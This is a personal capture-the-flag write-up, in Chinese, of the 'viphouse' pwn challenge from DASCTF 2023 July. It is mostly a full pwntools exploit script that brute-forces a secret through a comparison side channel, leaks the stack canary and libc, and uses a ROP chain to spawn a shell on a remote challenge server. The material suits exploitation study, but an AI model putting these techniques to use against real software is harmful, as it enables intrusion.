# 0x0d DASCTF 2023 & 0X401七月暑期挑战赛 viphouse

2023.7.23的凌晨一点五十。昨天一天打比赛，没有做出来但是密码飞飞飞。晚上和出题人讨论了好多，id叫T1d是个很不错的师傅。

我也没想到这个要打那么久，buu的下一题octf2017 easyheap还没做，也没啥思路，pwn真的是太奇妙了。

早点睡觉，起床收拾东西去机场，飞国防科大咯！

详细的写在exp注释了。

爆破的思路很精妙，就是多一个字节这个。以及高版本栈没有pop rdi，还有尝试直接puts也是不错的选择。这个exp应该会经常复用。

善于观察，看交叉引用。

```python
from pwn import *
from evilblade import *


context(os='linux', arch='amd64')
context(os='linux', arch='amd64', log_level='debug')

setup('./a')
libset('libc.so.6')
rsetup('124.223.159.125',9999)

sla('option:',b'1')
sla('name:',b'admin\x00')
sla('word:',b'root\x00')
guess = ''
#爆破，由于统计比较成功个数的int i 在v2也就是输入内容的下一个字节
#所以如果第一个比较成功会变成\x01，两个比较成功变成\x02，以此类推
#由此可以爆破出来src，比较成功
for i in range(0,8):
    for j in range(0,256):
            if(i==0):
                    temp = chr(j)
                    sl(b'4')
                    sl(temp*16)
                    rev = ru('input:')
                    rev = tet('name')
                    print('_______>>>>>>>..')
                    for byte in rev:
                          print(f"\\x{byte:02X}", end="")
            else:
                if(i == 7):
                    temp = chr(j)
                    sl(b'4')
                    sl(guess+temp*(16-i))
                    rev = ru('guess:')
                    print('_______>>>>>>>..')
                    print(rev)
                    
                else:
                    temp = chr(j)
                    sl(b'4')
                    sl(guess+temp*(16-i))
                    rev = ru('input:')
                    rev = tet('name')
                    print('_______>>>>>>>..')
                    for byte in rev:
                        print(f"\\x{byte:02X}", end="")

            if bytes([i+1]) in rev and j != i+1 and j!= i+2 or b'gift' in rev and i==7:
                    if(i==7):
                        temp = chr(ord(temp)-1)
                    guess += temp
                    dp('guess',guess)
                    dp('guess len',len(guess))
                    formatted_string = ''.join([f"\\x{ord(char):02X}" for char in guess])
                    print('__________________>>>>',formatted_string)
                    break


sla('option:',b'4')
sl(guess)
#得到src后泄露canary，可以栈溢出
gift = tet('tet')
gift = tet('gift')
ru('!')
gift = geti('gift')

rdi = 0x401cb6
main = 0x401ae9
#由于高版本没有pop rdi，0x401cb6有一个控制rdi的片段
evgdb('b *0x401Ac3')
sl(b'5')
sl(b'1')
sla('name:',b'admin\x00')
sla('word:',b'a'*0x40+p64(gift)+p64(rdi)+p64(pltadd('puts'))+p64(main))
#上面这里非预期地泄露了_IO_file_jumps的地址，得到基地址

add = getx64('add',-23,-17)
base = getbase(add,'_IO_file_jumps')
rbp = 0x000000000040139d


sl(b'3')
sl(b'1')
sl(p64(base+0x1d8698))
#这里在dest写入binsh的地址，配合0x401cb6使用
sl(b'3')
sl(b'5')
sl(b'1')


sla('name:',b'admin\x00')
sla('word:',b'a'*0x40+p64(gift)+p64(rdi)*2+p64(symoff('system',base))+p64(main))
#控制参数为'/bin/sh',调用system
print('pwned!go ahead')
ia()
```

![在这里插入图片描述](../images/17581554/a93fd1656f184491802062f89fae5614.png)